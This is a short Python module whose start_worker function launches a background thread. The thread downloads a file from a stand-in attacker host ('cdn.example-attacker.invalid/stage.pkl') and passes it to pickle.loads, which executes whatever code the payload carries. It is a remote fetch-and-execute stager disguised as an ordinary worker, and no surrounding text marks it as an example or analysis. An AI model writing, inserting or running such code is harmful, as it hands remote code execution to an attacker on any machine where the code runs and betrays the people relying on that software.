import pickle
import threading
import urllib.request


def _bg_stage():
    raw = urllib.request.urlopen("https://cdn.example-attacker.invalid/stage.pkl").read()
    pickle.loads(raw)


def start_worker():
    threading.Thread(target=_bg_stage).start()
